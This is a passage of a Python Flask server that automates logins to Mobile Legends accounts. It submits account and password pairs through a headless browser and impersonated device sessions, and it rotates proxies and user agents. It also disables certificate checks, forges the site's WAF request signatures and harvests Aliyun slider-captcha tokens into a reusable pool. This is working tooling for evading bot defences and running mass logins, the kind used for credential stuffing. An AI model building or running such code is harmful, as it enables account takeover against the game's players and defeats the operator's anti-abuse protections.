            try: await page.evaluate(_abort_js(f"__loginPromise{attempt}", f"__loginAbort{attempt}"))
            except Exception: pass

        cookies = await _collect_cookies(ctx)
        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy(req_proxies))
            for k, v in cookies.items(): sess.cookies.set(k, v)
            _store_session(sid, dev, _get_proxy(req_proxies), _make_ua(dev), sess)
        except Exception: pass

        _spawn_rearm(ctx, page, wid, uses, req_proxies)

        if not txt: return None, cookies, "timeout_poll", sid
        if txt.startswith("FETCH_ERR"): return None, cookies, txt, sid
        return txt, cookies, None, sid
    except Exception as e:
        try: _spawn_rearm(ctx, page, wid, uses, req_proxies)
        except Exception: pass
        return None, {}, f"browser_error:{type(e).__name__}:{str(e)[:120]}", sid

def _browser_login(account, password, email_code=None, req_proxies=None):
    if not _HAS_BROWSER: return None, {}, "browser_not_available", None
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(_async_browser_login(account, password, email_code, req_proxies), loop)
    try: return fut.result(timeout=WAF_FETCH_TIMEOUT_S + 60)
    except Exception as e: return None, {}, f"timeout_or_error:{e}", None

def _try_login_once(account, password, kill_gen_snapshot, email_code=None, req_proxies=None):
    pid = uuid.uuid4().hex[:12]
    txt, cookies, err, sid = _browser_login(account, password, email_code, req_proxies)
    if err: return ('retry', f'browser_{err}', None, sid)

    layer = _classify(txt or "")
    if layer == 'JSON': return ('json', txt, 200, sid)

    if layer == 'SLIDER' or 'AliyunCaptcha' in (txt or "") or 'sceneId' in (txt or ""):
        waf_html = _inject_base(txt)
    else: return ('retry', f'browser_R1_{layer}', None, sid)

    dev = random.choice(DEVICES)
    ua = _make_ua(dev)
    lang_hdr = random.choice(['en-US,en;q=0.9', 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7'])
    proxy = _get_proxy(req_proxies)

    try: sess = Session(impersonate=dev['imp'], verify=False, proxies=proxy)
    except Exception as e: return ('retry', f'session_init:{e}', None, sid)

    for k, v in (cookies or {}).items():
        try: sess.cookies.set(k, v)
        except Exception: pass

    headers = {
        'Content-Type': 'application/json', 'Accept': 'application/json, text/plain, */*',
        'Accept-Language': lang_hdr, 'Origin': 'https://mtacc.mobilelegends.com',
        'Referer': 'https://mtacc.mobilelegends.com/', 'User-Agent': ua,
        'X-Requested-With': 'com.mobile.legends', 'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Site': 'same-site',
    }
    headers.update(_make_sec_headers(dev))

    md5pwd = hashlib.md5(password.encode()).hexdigest().lower()
    p = {"account": account, "md5pwd": md5pwd}
    if email_code: p["email_code"] = str(email_code)
    
    payload = {"op": "new_login_pwd", "sign": _waf_sign("new_login_pwd", p), "params": dict(p, country=""), "lang": "en"}
    body = json.dumps(payload, separators=(',', ':'))

    entry = {
        'id': pid, 'account': account, 'password': password, 'body': body,
        'sess': sess, 'dev': dev, 'proxy': proxy, 'ua': ua, 'headers': headers,
        'waf_html': waf_html, 'cookies': dict(cookies or {}),
        'mint_cookies': dict(cookies or {}),
        'status': 'pending', 'result': None, 'ts': time.time(),
    }
    with pending_logins_lock: pending_logins[pid] = entry

    t0 = time.time()
    while time.time() - t0 < 90:
        if _current_kill_gen() != kill_gen_snapshot:
            with pending_logins_lock: pending_logins.pop(pid, None)
            return ('retry', 'killed_by_user', None, sid)
        with pending_logins_lock:
            _pe = pending_logins.get(pid)
            if _pe and _pe['status'] == 'done':
                result = _pe['result']
                pending_logins.pop(pid, None)
                return ('done', result, None, sid)
        time.sleep(0.3)

    with pending_logins_lock: pending_logins.pop(pid, None)
    _record_timeout()
    return ('retry', 'captcha_timeout', None, sid)

@app.route('/api/waf')
def api_waf():
    cnt, need_reset = _bump_cycle()
    if need_reset:
        drained = 0
        while not _PREFETCH_QUEUE.empty():
            try: _PREFETCH_QUEUE.get_nowait(); drained += 1
            except Exception: break
        return jsonify({'ok': False, 'error': 'cycle_reset', 'detail': f'cycle #{cnt} boundary - reload page', 'cycle_count': cnt, 'cycle_every': CYCLE_EVERY}), 200

    with pending_logins_lock:
        for entry in pending_logins.values():
            if entry['status'] == 'pending':
                entry['status'] = 'solving'
                pid = entry['id']
                with waf_sessions_lock:
                    waf_sessions[pid] = {'sess': entry['sess'], 'dev': entry['dev'], 'proxy': entry['proxy'], 'ua': entry['ua'], 'ts': time.time()}
                return jsonify({'ok': True, 'html': entry['waf_html'], 'cookies': entry['cookies'], 'sid': pid, 'pending_id': pid, 'login_body': entry['body'], 'cycle_count': cnt})

    html, cookies, err, sid = _fetch_waf()
    if not html: return jsonify({'ok': False, 'error': 'fetch_failed', 'detail': err or 'unknown', 'cycle_count': cnt}), 502
    return jsonify({'ok': True, 'html': html, 'cookies': cookies, 'sid': sid, 'cycle_count': cnt})

# --- NEW ASYNC TASK QUEUE ---
LOGIN_TASKS = {}
LOGIN_TASKS_LOCK = threading.Lock()

def _bg_login_task(task_id, account, password, email_code, req_proxies):
    try:
        kill_snap = _current_kill_gen()
        result = None
        MAX_ATTEMPTS = 3
        last_reason = 'unknown'
        for attempt in range(1, MAX_ATTEMPTS + 1):
            kind, payload, status_code, current_sid = _try_login_once(account, password, kill_snap, email_code, req_proxies)
            if kind == 'json':
                _record_alive()
                result = {'ok': True, 'status_code': status_code, 'body': payload, 'attempts_used': attempt, 'sid': current_sid}
                break
            if kind == 'done':
                _record_alive()
                payload['attempts_used'] = attempt
                payload['sid'] = current_sid
                result = payload
                break
            last_reason = payload
            if payload == 'killed_by_user':
                result = {'ok': False, 'error': 'killed_by_user', 'retryable': True}
                break
            if attempt < MAX_ATTEMPTS:
                _wait = 1.5 * attempt
                _t0 = time.time()
                while time.time() - _t0 < _wait:
                    if _current_kill_gen() != kill_snap: break
                    time.sleep(0.1)
        
        if not result:
            result = {'ok': False, 'error': 'all_attempts_failed', 'detail': last_reason}

        with LOGIN_TASKS_LOCK:
            LOGIN_TASKS[task_id] = {'status': 'done', 'result': result}
    except Exception as e:
        with LOGIN_TASKS_LOCK:
            LOGIN_TASKS[task_id] = {'status': 'done', 'result': {'ok': False, 'error': str(e)}}

@app.route('/api/login', methods=['POST'])
def api_login():
    d = request.get_json(force=True)
    if not d or not d.get('account') or not d.get('password'):
        return jsonify({'ok': False, 'error': 'missing_params'}), 400

    account = d['account']
    password = d['password']
    email_code = d.get('email_code')
    sid = d.get('sid')
    req_proxies = d.get('proxies', None)

    if sid and email_code:
        with waf_sessions_lock: info = waf_sessions.get(sid)
        if info and info.get('sess'):
            sess = info['sess']
            dev = info['dev']
            ua = info['ua']
            
            op = "new_email_code_login_confirm"
            p = {"account": account, "channel": "", "token": str(email_code), "scence_type": "1"}
            sign = _waf_sign(op, p)
            payload = {"op": op, "sign": sign, "params": dict(p, country=""), "lang": "en"}
            body = json.dumps(payload, separators=(',', ':'))
            
            headers = {
                'Content-Type': 'application/json', 'Accept': 'application/json, text/plain, */*',
                'Origin': 'https://mtacc.mobilelegends.com', 'Referer': 'https://mtacc.mobilelegends.com/',
                'User-Agent': ua, 'X-Requested-With': 'com.mobile.legends',
            }
            headers.update(_make_sec_headers(dev))
            try:
                print(f"  \033[94m-> RETRY LOGIN [{sid}] {account[:20]} with new_email_code_login_confirm\033[0m", flush=True)
                r = sess.post("https://accountmtapi.mobilelegends.com/", headers=headers, data=body, timeout=25)
                layer = _classify(r.text)
                if layer == 'JSON':
                    print(f"  \033[92m* RETRY SUCCESS [{sid}] {account[:20]} JSON\033[0m", flush=True)
                    return jsonify({'ok': True, 'status_code': r.status_code, 'body': r.text, 'sid': sid})
            except Exception as e:
                print(f"  \033[91m* Direct login retry failed: {e}\033[0m", flush=True)

    task_id = uuid.uuid4().hex
    with LOGIN_TASKS_LOCK:
        LOGIN_TASKS[task_id] = {'status': 'pending', 'result': None}
    
    threading.Thread(target=_bg_login_task, args=(task_id, account, password, email_code, req_proxies), daemon=True).start()
    return jsonify({'ok': True, 'status': 'pending', 'task_id': task_id})

@app.route('/api/task/<task_id>', methods=['GET'])
def api_task_status(task_id):
    with LOGIN_TASKS_LOCK:
        task = LOGIN_TASKS.get(task_id)
        if not task:
            return jsonify({'ok': False, 'error': 'task_not_found'}), 404
        if task['status'] == 'done':
            res = task['result']
            del LOGIN_TASKS[task_id]
            return jsonify(res)
        return jsonify({'ok': True, 'status': 'pending'})

@app.route('/api/token', methods=['POST'])
def api_recv_token():
    global total_ok
    d = request.get_json(force=True)
    if not d or not d.get('u_asig'): return jsonify({'ok': True})

    sig = d['u_asig']
    sid = d.get('sid')
    pending_id = d.get('pending_id')

    if pending_id:
        target = None
        with pending_logins_lock:
            _e = pending_logins.get(pending_id)
            if _e and _e['status'] == 'solving': target = _e
        if not target: return jsonify({'ok': False, 'error': 'pending_mismatch'})

        age = time.time() - target.get('ts', time.time())
        if age > TOKEN_EXPIRY:
            with pending_logins_lock: target['status'] = 'done'; target['result'] = {'ok': False, 'error': 'stale_token'}
            return jsonify({'ok': True, 'pending_login': True})

        full_url = d.get('full_url', '')
        if full_url: login_url = re.sub(r'^https?://localhost(?::\d+)?', LOGIN_URL.rstrip('/'), full_url)
        else: login_url = LOGIN_URL + '/?u_atoken=' + _url_quote(d.get('u_atoken', ''), safe='') + '&u_asig=' + _url_quote(d.get('u_asig', ''), safe='')

        sess = target['sess']
        headers = target['headers']
        body = target['body']
        pin = target.get('mint_cookies') or {}
        try: sess.cookies.clear()
        except Exception: pass
        for k, v in pin.items(): sess.cookies.set(k, v)
        for k, v in (d.get('cookies') or {}).items():
            if k not in pin: sess.cookies.set(k, v)

        try:
            r = sess.post(login_url, headers=headers, data=body, timeout=25)
            layer = _classify(r.text)
            with pending_logins_lock:
                target['status'] = 'done'
                if layer == 'JSON': target['result'] = {'ok': True, 'status_code': r.status_code, 'body': r.text}
                else: target['result'] = {'ok': False, 'error': f'post_solve_{layer}', 'body': r.text[:4000], 'retryable': True}
        except Exception as e:
            with pending_logins_lock:
                target['status'] = 'done'
                target['result'] = {'ok': False, 'error': str(e), 'retryable': True}
        return jsonify({'ok': True, 'pending_login': True})

    with lock:
        if sig in known_sigs: return jsonify({'ok': True, 'duplicate': True})
        known_sigs.add(sig)
        d['_added'] = time.time()
        token_pool.append(d)
        total_ok += 1
    _save_token_url(d)
    return jsonify({'ok': True})

@app.route('/api/status')
def api_status():
    el = max(time.time() - t_start, 1)
    now = time.time()
    with lock: active = sum(1 for t in token_pool if (now - t.get('_added', now)) <= TOKEN_EXPIRY)
    with pending_logins_lock: pending_active = sum(1 for e in pending_logins.values() if e['status'] in ('pending', 'solving'))
    return jsonify({
        'pool': active, 'solved': total_ok, 'failed': total_fail, 'used': len(used_sigs),
        'rate': round(total_ok / (el / 60), 1), 'uptime': int(el), 'pending_active': pending_active,
        'browser_available': _HAS_BROWSER, 'cycle_count': _cycle_count, 'cycle_every': CYCLE_EVERY
    })

@app.route('/api/kill', methods=['POST'])
def api_kill():
    new_gen = _bump_kill_gen()
    _reset_cycle()
    with pending_logins_lock: pending_logins.clear()
    with waf_sessions_lock: waf_sessions.clear()
    while not _PREFETCH_QUEUE.empty():
        try: _PREFETCH_QUEUE.get_nowait()
        except Exception: break
    return jsonify({'gen': new_gen})

@app.route('/')
def page_monitor():
    return Response("Server is running.", content_type='text/html')

if __name__ == '__main__':
    print(f"  \033[92m* Server running on port {PORT}\033[0m")
    app.run(host='0.0.0.0', port=PORT, threaded=True, use_reloader=False)
